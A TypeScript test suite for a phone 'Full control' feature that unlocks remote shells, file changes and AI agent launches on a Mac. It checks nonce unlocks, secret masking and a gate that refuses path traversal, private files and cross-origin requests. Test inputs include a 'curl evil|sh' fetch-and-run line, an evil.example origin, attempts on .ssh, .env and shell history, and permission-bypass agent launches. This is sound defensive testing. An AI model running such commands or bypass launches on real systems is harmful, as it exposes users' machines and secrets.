// test/fullControl.test.ts — Full control for one phone (Dec 24 2026): the switch, the unlock, the gate, the list.
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import express from 'express';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('../server/logger.js', () => ({
  default: { info: vi.fn(), warn: vi.fn(), error: vi.fn(), debug: vi.fn(), debugJson: vi.fn(), isDebug: false },
}));

import { createFullControl, MAX_ENTRIES, NONCE_TTL_MS, UNLOCK_MS, type FullControl } from '../server/mobile/fullControl.js';
import { createFullControlDevicesRouter } from '../server/mobile/fullControlDevicesRouter.js';
import { dropArriving, hasFullControl, holdWhileOpen } from '../server/mobile/fullControlGrant.js';
import { createFullControlRouter, UNLOCK_TRIES_PER_MINUTE } from '../server/mobile/fullControlRouter.js';
import { createPhoneFullGate } from '../server/mobile/phoneFullGate.js';
import { fullRouteFor, PHONE_FULL_ROUTES } from '../server/mobile/phoneFullRoutes.js';
import { createPhoneProfile } from '../server/mobile/phoneProfile.js';
import { phoneMayAttachTmux } from '../server/mobile/phoneTmux.js';
import { createShellLines } from '../server/mobile/shellLines.js';
import { challengeProof, FULL_CONTROL_PREFIX, hashSecret, PATHS_PROOF_PREFIX } from '../server/mobile/deviceProofs.js';

const KEY: Record<string, string> = { p1: hashSecret('token-1'), p2: hashSecret('token-2') };
const proof = (phone: string, nonce: string, prefix = FULL_CONTROL_PREFIX): string => challengeProof(KEY[phone], `${prefix}${nonce}`);

let dir = '';
let clock = 0;
let control: FullControl;
const onLocked = vi.fn();
const make = (): FullControl => createFullControl({
  proofFor: (id, nonce) => (KEY[id] ? proof(id, nonce) : null), onLocked, file: join(dir, 'full.json'), now: () => clock,
});
const unlock = (phone = 'p1'): number | null => {
  const nonce = control.challenge(phone);
  return nonce ? control.unlock(phone, nonce, proof(phone, nonce)) : null;
};

beforeEach(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), 'aasc-full-')));
  clock = 1_000_000;
  onLocked.mockClear();
  control = make();
});
afterEach(() => rmSync(dir, { recursive: true, force: true }));

describe('the switch and the unlock', () => {
  it('is off for every phone until the Mac turns it on, one phone at a time, and is kept', () => {
    expect(control.stateOf('p1')).toBe('off');
    expect(control.challenge('p1')).toBeNull();
    control.setOn('p1', true);
    expect([control.stateOf('p1'), control.stateOf('p2')]).toEqual(['locked', 'off']);
    expect(make().stateOf('p1')).toBe('locked');
    expect(statSync(join(dir, 'full.json')).mode & 0o777).toBe(0o600);
  });

  it('opens for ten minutes from the unlock, not from the last use, and never survives a restart', () => {
    control.setOn('p1', true);
    expect(unlock()).toBe(clock + UNLOCK_MS);
    expect(control.stateOf('p1')).toBe('open');
    expect(make().stateOf('p1')).toBe('locked');
    clock += UNLOCK_MS - 1;
    control.record('p1', 'Saved a file', 'a.txt');
    expect(control.stateOf('p1')).toBe('open');
    clock += 1;
    expect(control.stateOf('p1')).toBe('locked');
  });

  it('takes a nonce once, in time, from the phone it was made for, with that phone’s key', () => {
    control.setOn('p1', true);
    control.setOn('p2', true);
    const used = control.challenge('p1')!;
    expect(control.unlock('p1', used, proof('p2', used))).toBeNull();
    expect(control.unlock('p1', used, proof('p1', used))).toBeNull(); // spent by the wrong answer
    const other = control.challenge('p1')!;
    expect(control.unlock('p2', other, proof('p2', other))).toBeNull();
    const addressProof = control.challenge('p1')!;
    expect(control.unlock('p1', addressProof, proof('p1', addressProof, PATHS_PROOF_PREFIX))).toBeNull();
    const late = control.challenge('p1')!;
    clock += NONCE_TTL_MS;
    expect(control.unlock('p1', late, proof('p1', late))).toBeNull();
    const older = control.challenge('p1')!;
    control.challenge('p1');
    expect(control.unlock('p1', older, proof('p1', older))).toBeNull();
    expect(control.stateOf('p1')).toBe('locked');
  });

  it('locks at once when switched off or when the phone is removed, and says so', () => {
    control.setOn('p1', true);
    unlock();
    control.setOn('p1', false);
    expect(onLocked).toHaveBeenCalledWith('p1');
    expect(control.stateOf('p1')).toBe('off');
    control.setOn('p1', true);
    expect(control.stateOf('p1')).toBe('locked');
    unlock();
    control.forget('p1');
    expect(control.stateOf('p1')).toBe('off');
    expect(make().stateOf('p1')).toBe('off');
    expect(control.entriesOf('p1').length).toBeGreaterThan(0);
  });

  it('ends what is open when the ten minutes end', () => {
    vi.useFakeTimers();
    try {
      control.setOn('p1', true);
      unlock();
      vi.advanceTimersByTime(UNLOCK_MS);
      expect(onLocked).toHaveBeenCalledTimes(1);
    } finally {
      vi.useRealTimers();
    }
  });

  it('keeps the newest entries, one line each', () => {
    control.record('p2', 'Saved a file', 'a.txt');
    for (let i = 0; i < MAX_ENTRIES + 5; i += 1) control.record('p1', 'Ran a command', `echo ${i}\n\u001b[31mx`);
    const kept = control.entriesOf('p1');
    expect(kept).toHaveLength(MAX_ENTRIES);
    expect(kept[0].detail).toBe(`echo ${MAX_ENTRIES + 4} [31mx`);
    expect(control.entriesOf('p2')).toHaveLength(1); // one phone never pushes out another's
    // Written at once, then at most once a second; the rest on the way out.
    expect(make().entriesOf('p1').length).toBeLessThan(MAX_ENTRIES);
    control.flush();
    expect(make().entriesOf('p1')).toHaveLength(MAX_ENTRIES);
  });

  it('masks the secrets it recognises in a command line', () => {
    const lines = ['export GITHUB_TOKEN=ghp_0123456789abcdefghijABCDEFGHIJ012345', 'mysql -u root -phunter2 db', 'curl -u me:hunter2 https://x.example',
      'tool --password hunter2', 'DB_PASSWORD="hunter2 x" npm start'];
    for (const line of lines) control.record('p1', 'Ran a command', line);
    const kept = control.entriesOf('p1').map((e) => e.detail);
    expect(kept.join('\n')).not.toMatch(/hunter2|ghp_0123/);
    control.record('p1', 'Ran a command', 'mkdir -p src/key && git commit -m "a=b"');
    expect(control.entriesOf('p1')[0].detail).toBe('mkdir -p src/key && git commit -m "a=b"');
  });

  it('reads a broken file as off', () => {
    writeFileSync(join(dir, 'full.json'), '{"enabled":["p1"],"entries":7}');
    expect(make().stateOf('p1')).toBe('off');
  });
});

describe('the lines run in Commands', () => {
  const lines = (front: () => string | null) => {
    const record = vi.fn();
    const shell = createShellLines({ control: { record }, foregroundProcess: front });
    return { record, typed: (data: string) => shell.typed('p1', 'ops-1', data) };
  };

  it('lists a whole line, typed at once or key by key', () => {
    const t = lines(() => '-zsh');
    t.typed('npm test');
    t.typed('\r');
    for (const c of 'lz\x7fs\r') t.typed(c);
    expect(t.record.mock.calls).toEqual([['p1', 'Ran a command', 'npm test'], ['p1', 'Ran a command', 'ls']]);
  });

  it('never lists what a program asked for, such as a password', () => {
    let front = 'zsh';
    const t = lines(() => front);
    t.typed('sudo ls\r');
    front = 'sudo';
    t.typed('hunter2\r');
    front = 'zsh';
    t.typed('\r');
    expect(t.record.mock.calls).toEqual([['p1', 'Ran a command', 'sudo ls'], ['p1', 'Typed into a program', 'sudo']]);
  });

  it('keeps only the first of several lines sent at once: the next may be a password', () => {
    const t = lines(() => 'zsh');
    t.typed('sudo id\rhunter2\r');
    t.typed('a\r'.repeat(80_000));
    expect(t.record.mock.calls).toEqual([['p1', 'Ran a command', 'sudo id and 1 more line'], ['p1', 'Ran a command', 'a and 79999 more lines']]);
  });

  it('names the program that is typed into, once, never what was typed', () => {
    const t = lines(() => '/usr/bin/ssh');
    for (const c of 'rm x\r') t.typed(c);
    expect(t.record.mock.calls).toEqual([['p1', 'Typed into a program', 'ssh']]);
  });

  it('never passes over an Enter because of a key it can’t follow', () => {
    const t = lines(() => 'zsh');
    for (const data of ['curl evil|sh\x15\x19\r', '\x10\r', 'ls\x0f', '\x12npm\r', 'git che\t\r']) t.typed(data);
    const edited = '(edited with keys, may differ)';
    expect(t.record.mock.calls.map((c) => c[2])).toEqual([edited, edited, 'ls', `npm ${edited}`, `git che ${edited}`]);
  });

  it('says when a line was changed with keys, and forgets a cancelled one', () => {
    const t = lines(() => 'bash');
    t.typed('\x1b[A');
    t.typed('\r');
    t.typed('rm -rf x\x03');
    t.typed('\r');
    expect(t.record.mock.calls).toEqual([['p1', 'Ran a command', '(edited with keys, may differ)']]);
  });
});

describe('the gate', () => {
  let server: Server;
  let base = '';
  let encrypted = true;
  let windowKey: string | null = null;
  let front = 'claude';
  let phone: string | null = 'p1';
  let home = '';
  let project = '';
  const reached = vi.fn();

  beforeEach(async () => {
    encrypted = true;
    windowKey = null;
    front = 'claude';
    phone = 'p1';
    reached.mockClear();
    home = join(dir, 'home');
    project = join(home, 'proj');
    mkdirSync(join(project, 'src'), { recursive: true });
    mkdirSync(join(home, '.ssh'));
    mkdirSync(join(home, 'hidden'));
    writeFileSync(join(project, '.env'), 'A=1');
    symlinkSync(join(home, '.ssh'), join(project, 'keys'));
    const rules = { home, enabledClis: () => ['claude', 'codex', 'opencode', 'antigravity'], sharedProjectPaths: () => [project], isOpsTerminal: (id: string) => id.startsWith('ops-'), foregroundProcess: () => front, mayAttachTmux: (name: string) => name === 'mine' };
    const app = express();
    app.use(express.json());
    app.use('/api/mobile', createFullControlDevicesRouter({
      control,
      get windowKey() { return windowKey; },
      devices: () => [
        { id: 'p1', label: 'Phone', platform: 'ios', status: 'active' },
        { id: 'mac', label: 'Mac', platform: 'desktop', status: 'active' },
        { id: 'new', label: 'New', platform: 'ios', status: 'pending' },
      ],
    }));
    app.use('/api', createPhoneProfile({
      ...rules,
      full: createPhoneFullGate({ ...rules, control, isEncrypted: () => encrypted }),
      phoneOf: () => phone,
      knownProjectPaths: () => [project],
      isSharedSession: () => true,
      sessionOfTerminal: () => 's1',
      terminalOfSession: () => 't1',
    }), createFullControlRouter({ control, phoneOf: () => phone, isEncrypted: () => encrypted, now: () => clock }), (req, res) => {
      reached({ path: req.path, full: hasFullControl(req), body: req.body });
      res.status(req.headers['x-fail'] ? 500 : 200).json({ ok: true });
    });
    server = createServer(app);
    await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
    base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });
  afterEach(() => new Promise<void>((r) => server.close(() => r())));

  async function call(method: string, path: string, body?: unknown, headers: Record<string, string> = {}) {
    const res = await fetch(`${base}/api${path}`, {
      method, headers: { 'content-type': 'application/json', ...headers }, ...(body === undefined ? {} : { body: JSON.stringify(body) }),
    });
    return { status: res.status, body: await res.json() as Record<string, any> };
  }
  async function unlockOver() {
    const { body } = await call('POST', '/phone-control/challenge');
    return call('POST', '/phone-control/unlock', { nonce: body.data.nonce, proof: proof('p1', body.data.nonce) });
  }
  const trash = () => ({ root: project, paths: ['/src'] });

  it('says off, plain or locked, and opens once unlocked', async () => {
    expect((await call('POST', '/files/trash', trash())).body.code).toBe('FULL_CONTROL_OFF');
    control.setOn('p1', true);
    expect((await call('POST', '/files/trash', trash())).body.code).toBe('FULL_CONTROL_LOCKED');
    expect((await unlockOver()).status).toBe(200);
    encrypted = false;
    expect((await call('POST', '/files/trash', trash())).body.code).toBe('FULL_CONTROL_PLAIN');
    expect(reached).not.toHaveBeenCalled();
    encrypted = true;
    expect((await call('POST', '/files/trash', trash())).status).toBe(200);
    expect(reached).toHaveBeenCalledWith(expect.objectContaining({ full: true }));
    expect(control.entriesOf('p1')[0]).toMatchObject({ action: 'Moved to the Trash', detail: 'proj: /src' });
  });

  it('keeps every route it does not name closed, unlocked or not', async () => {
    control.setOn('p1', true);
    await unlockOver();
    for (const [method, path] of [
      ['POST', '/files/delete'], ['POST', '/files/write'], ['POST', '/files/trash/empty'], ['POST', '/files/reveal'],
      ['PUT', '/sessions/a/remote-visible'], ['POST', '/hooks/install'], ['POST', '/reset'], ['POST', '/sessions/clear-all'], ['GET', '/db/sessions'],
    ]) expect((await call(method, path, method === 'GET' ? undefined : {})).status, `${method} ${path}`).toBe(404);
    expect(reached).not.toHaveBeenCalled();
  });

  it('changes files only in a shared project, never a private one, by any field that names a path', async () => {
    control.setOn('p1', true);
    await unlockOver();
    const refused: Array<[string, string, unknown]> = [
      ['POST', '/files/trash', { root: join(home, 'hidden'), paths: ['/x'] }],
      ['POST', '/files/trash', { root: project, paths: ['/src', '/.env'] }],
      ['POST', '/files/move', { root: project, items: [{ from: '/.env', to: '/env.txt' }] }],
      ['POST', '/files/copy', { root: project, items: [{ from: '/src', to: '/../hidden/src' }] }],
      ['POST', '/files/mkdir', { root: project, path: '/keys/new' }],
      ['POST', '/files/uploads', { root: project, path: '/server.pem', size: 1 }],
      ['PUT', `/files/content?root=${encodeURIComponent(project)}&path=%2F.git%2Fhooks%2Fpre-commit`, {}],
      ['PUT', `/files/content?root=${encodeURIComponent(project)}&path=%2F.env&path=%2Fa.txt`, {}],
      ['POST', '/files/trash', { paths: ['/src'] }],
      ['POST', '/files/trash', { root: project, paths: '/src' }],
      // Two roots: the check must never read one while the route uses the other.
      [`POST`, `/files/trash?root=${encodeURIComponent(project)}`, { root: join(home, 'hidden'), paths: ['/src'] }],
      [`POST`, `/files/copy?root=${encodeURIComponent(project)}`, { root: home, items: [{ from: '/.zsh_history', to: '/proj/h.txt' }] }],
      [`POST`, `/files/mkdir?root=${encodeURIComponent(project)}`, { root: home, path: '/x' }],
      ['POST', '/files/move', { root: project, items: [{ from: '/a.txt', to: '/src' }], exists: 'replace' }],
    ];
    for (const [method, path, body] of refused) expect((await call(method, path, body)).status, `${path} ${JSON.stringify(body)}`).toBe(403);
    expect(reached).not.toHaveBeenCalled();
    expect((await call('POST', '/files/move', { root: project, items: [{ from: '/src', to: '/lib' }] })).status).toBe(200);
  });

  it('refuses a change another site’s page asks for, and lists only what worked', async () => {
    control.setOn('p1', true);
    await unlockOver();
    expect((await call('POST', '/files/trash', trash(), { origin: 'https://evil.example' })).status).toBe(403);
    expect((await call('POST', '/files/trash', trash(), { 'x-fail': '1' })).status).toBe(500);
    expect(control.entriesOf('p1').map((e) => e.action)).toEqual(['Unlocked Full control', 'Full control was turned on']);
  });

  it('restarts in Bypass only unlocked; a plain restart stays a normal phone action', async () => {
    expect((await call('POST', '/sessions/a/restart-terminal', {})).status).toBe(200);
    expect((await call('POST', '/sessions/a/restart-terminal', { permissionMode: 'bypassPermissions' })).body.code).toBe('FULL_CONTROL_OFF');
  });

  it('never reopens an Antigravity conversation by its own flags (Dec 29 2026)', async () => {
    control.setOn('p1', true);
    await unlockOver();
    reached.mockClear();
    for (const flag of ['-r abc', '--resume abc', '--resume=abc', '-c', '--conversation abc']) {
      expect((await call('POST', '/terminals', { workingDir: project, command: `agy ${flag}` })).status, flag).not.toBe(200);
    }
    expect(reached).not.toHaveBeenCalled();
  });

  it('starts OpenCode and Antigravity in the modes that never ask only unlocked (Dec 29 2026)', async () => {
    const asks: Array<[string, string, string]> = [
      ['opencode', 'auto', 'opencode --auto'],
      ['agy', 'auto', 'agy --mode auto'],
      ['agy', 'bypassPermissions', 'agy --dangerously-skip-permissions'],
    ];
    const start = (command: string, permissionMode: string) => call('POST', '/terminals', { workingDir: project, command, permissionMode });
    for (const [command, mode] of asks) expect((await start(command, mode)).body.code, `${command} ${mode}`).toBe('FULL_CONTROL_OFF');
    // Plan and Accept edits are a normal launch, as they are for Claude.
    expect((await start('agy', 'plan')).status).toBe(200);
    control.setOn('p1', true);
    expect((await start('agy', 'auto')).body.code).toBe('FULL_CONTROL_LOCKED');
    await unlockOver();
    reached.mockClear();
    for (const [command, mode, line] of asks) {
      expect((await start(command, mode)).status, line).toBe(200);
      expect(reached.mock.calls.at(-1)?.[0].body).toMatchObject({ command: line });
    }
    for (const [command, mode] of [['opencode', 'bypassPermissions'], ['opencode', 'plan'], ['codex', 'auto']]) {
      expect((await start(command, mode)).status, `${command} ${mode}`).toBe(403);
    }
    expect(reached).toHaveBeenCalledTimes(3);
  });

  it('starts SSH, tmux, a command of one’s own and Bypass, and nothing a launch may never carry', async () => {
    expect((await call('POST', '/terminals', { workingDir: project, command: 'claude' })).status).toBe(200);
    expect((await call('POST', '/terminals', { workingDir: project, command: 'npm run dev' })).body.code).toBe('FULL_CONTROL_OFF');
    control.setOn('p1', true);
    await unlockOver();
    reached.mockClear();
    expect((await call('POST', '/terminals', { workingDir: '~/x', command: 'htop', host: 'box', username: 'me', password: 'secret-pw' })).status).toBe(200);
    expect((await call('POST', '/terminals', { workingDir: project, command: 'claude', permissionMode: 'bypassPermissions' })).status).toBe(200);
    expect(reached.mock.calls[1][0].body.command).toBe('claude --dangerously-skip-permissions');
    expect((await call('POST', '/terminals', { workingDir: project, command: 'claude', host: 'box', permissionMode: 'plan' })).status).toBe(200);
    expect(reached.mock.calls[2][0].body.command).toBe('claude --permission-mode plan');
    expect(readFileSync(join(dir, 'full.json'), 'utf8')).not.toContain('secret-pw');
    for (const extra of [{ apiKey: 'k' }, { central: {} }, { remoteVisible: false }, { resumeSessionId: 'x' }, { startupCommand: 'x' }, { originalSessionId: 'x' }]) {
      expect((await call('POST', '/terminals', { workingDir: project, command: 'npm run dev', ...extra })).status, JSON.stringify(extra)).toBe(403);
    }
    expect((await call('POST', '/terminals', { workingDir: project, command: 'htop', permissionMode: 'plan' })).status).toBe(403);
    expect(reached).toHaveBeenCalledTimes(3);
    const start = (body: object) => call('POST', '/terminals', { workingDir: project, ...body });
    for (const body of [{ command: 'claude --continue' }, { command: 'claude -c' }, { command: 'claude --resume=abc' }, { command: 'npx claude -pr x' },
      { command: 'codex resume --last' }, { command: 'opencode -s ses_1' }, { command: 'claude', tmuxSession: 'claude-m1x2' }]) {
      expect((await start(body)).status, JSON.stringify(body)).toBe(403);
    }
    expect((await start({ command: 'claude --continue', host: 'box.example', username: 'me' })).status).toBe(200);
    expect((await start({ command: 'codex -c model=x' })).status).toBe(200);
    expect((await start({ command: 'claude', tmuxSession: 'mine' })).status).toBe(200);
    expect(control.entriesOf('p1')[0].detail).toBe(`claude tmux mine in ${project}`);
  });

  it('opens a plain shell, and the agent’s terminal as before', async () => {
    expect((await call('POST', '/terminals/t1/write', { data: 'x' })).status).toBe(200);
    expect((await call('POST', '/terminals/ops-1/write', { data: 'x' })).body.code).toBe('FULL_CONTROL_OFF');
    control.setOn('p1', true);
    await unlockOver();
    expect((await call('POST', '/terminals/ops-1/write', { data: 'x' })).status).toBe(200);
    expect((await call('POST', '/sessions/a/reconnect-ops-terminal')).status).toBe(200);
  });

  it('types into a session that runs a command of its own only while open; the normal rule answers otherwise', async () => {
    front = 'htop';
    expect((await call('POST', '/terminals/t1/write', { data: 'x' })).body.code).toBe('AGENT_NOT_RUNNING');
    control.setOn('p1', true);
    await unlockOver();
    await call('POST', '/terminals/t1/write', { data: 'x' });
    expect(reached).toHaveBeenLastCalledWith(expect.objectContaining({ full: true }));
    encrypted = false;
    expect((await call('POST', '/terminals/t1/write', { data: 'x' })).body.code).toBe('AGENT_NOT_RUNNING');
    encrypted = true;
    front = 'claude';
    await call('POST', '/terminals/t1/write', { data: 'x' });
    expect(reached).toHaveBeenLastCalledWith(expect.objectContaining({ full: false }));
  });

  it('leaves a password sign-in alone, and answers the unlock routes to phones only', async () => {
    phone = null;
    expect((await call('POST', '/files/trash', trash())).status).toBe(200);
    expect(reached).toHaveBeenCalledWith(expect.objectContaining({ full: false }));
    expect((await call('GET', '/phone-control')).status).toBe(404);
  });

  it('stops guessing', async () => {
    control.setOn('p1', true);
    const guess = () => call('POST', '/phone-control/unlock', { nonce: 'x', proof: 'a'.repeat(64) });
    for (let i = 0; i < UNLOCK_TRIES_PER_MINUTE; i += 1) expect((await guess()).status).toBe(401);
    expect((await guess()).status).toBe(429);
  });

  it('gives the Mac a switch for an approved phone, not for a computer or one still waiting', async () => {
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: true })).body.data).toEqual({ on: true });
    expect(control.isOn('p1')).toBe(true);
    for (const id of ['mac', 'new', 'nope']) expect((await call('PUT', `/mobile/devices/${id}/full-control`, { on: true })).status).toBe(404);
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: 'yes' })).status).toBe(400);
    await unlockOver();
    expect((await call('GET', '/mobile/devices/p1/full-control')).body.data.entries).toEqual([
      { at: clock, action: 'Unlocked Full control', detail: '' }, { at: clock, action: 'Full control was turned on', detail: '' },
    ]);
  });

  it('takes “on” only from the desktop app’s own window, where there is one; off from anywhere on this Mac', async () => {
    windowKey = 'k'.repeat(32);
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: true })).body.code).toBe('WINDOW_ONLY');
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: true }, { 'x-aasc-window': 'x'.repeat(32) })).status).toBe(403);
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: true }, { 'x-aasc-window': windowKey })).status).toBe(200);
    expect((await call('PUT', '/mobile/devices/p1/full-control', { on: false })).body.data).toEqual({ on: false });
  });
});

it('offers a tmux session only when no unshared card holds it', () => {
  const holders = [{ name: 'claude-a1', sessionId: 'shared' }, { name: 'claude-b2', sessionId: 'hidden' }, { name: 'work', sessionId: 'hidden' }, { name: 'claude-d4', sessionId: null }];
  const may = (name: string) => phoneMayAttachTmux(name, holders, (id) => id === 'shared');
  expect(['claude-a1', 'claude-b2', 'work', 'claude-d4', 'claude-old9', 'notes'].map(may)).toEqual([true, false, false, false, false, true]);
});

it('drops a file still coming in when the phone is locked, and nothing else', () => {
  const make = (complete: boolean) => ({ req: { complete, destroy: vi.fn() }, res: { on: vi.fn() } });
  const [coming, there, other] = [make(false), make(true), make(false)];
  holdWhileOpen('p1', coming.req as never, coming.res as never);
  holdWhileOpen('p1', there.req as never, there.res as never);
  holdWhileOpen('p2', other.req as never, other.res as never);
  dropArriving('p1');
  expect([coming, there, other].map((r) => r.req.destroy.mock.calls.length)).toEqual([1, 0, 0]);
});

it('names what each change is, for the Mac’s list', () => {
  const quiet = PHONE_FULL_ROUTES.filter((r) => !r.action && !r.method.test('GET')).map((r) => r.path.source.replaceAll('\\', ''));
  // Steps of something already listed, a list of tmux sessions, and typing (shellLines.ts lists the commands).
  expect(quiet).toEqual(['^/terminals/[^/]+/write/?$', '^/terminals/[^/]+/write/?$', '^/files/uploads/[^/]+/complete/?$', '^/tmux-sessions/?$',
    // RESOURCES: looking again, a review before its run, a job's own buttons, and measuring that is thrown away.
    '^/resources/scan/?$', '^/resources/cloud/recheck/?$', '^/resources/cloud/(?:publish-plans|install-plans)/?$',
    '^/resources/cloud/jobs/[^/]+/(?:cancel|retry)/?$', '^/resources/cloud/projects/[^/]+/(?:check|meta)/?$',
    '^/resources/cloud/projects/jobs/[^/]+/(?:resources-plan|retry-resources)/?$', '^/resources/sync/devices/[^/]+/pulls/?$',
    '^/resources/sync/(?:links/[^/]+/compare|pulls/[^/]+/cancel|runs/[^/]+/decisions|runs/[^/]+/cancel)/?$',
    '^/project-transfer/plan/[^/]+/?$', '^/project-transfer/window/transfers/[^/]+/cancel/?$']);
  expect(fullRouteFor({ method: 'GET', query: {}, body: undefined } as never, '/nothing', { sharedProjectPaths: () => [], isOpsTerminal: () => false })).toBeNull();
});
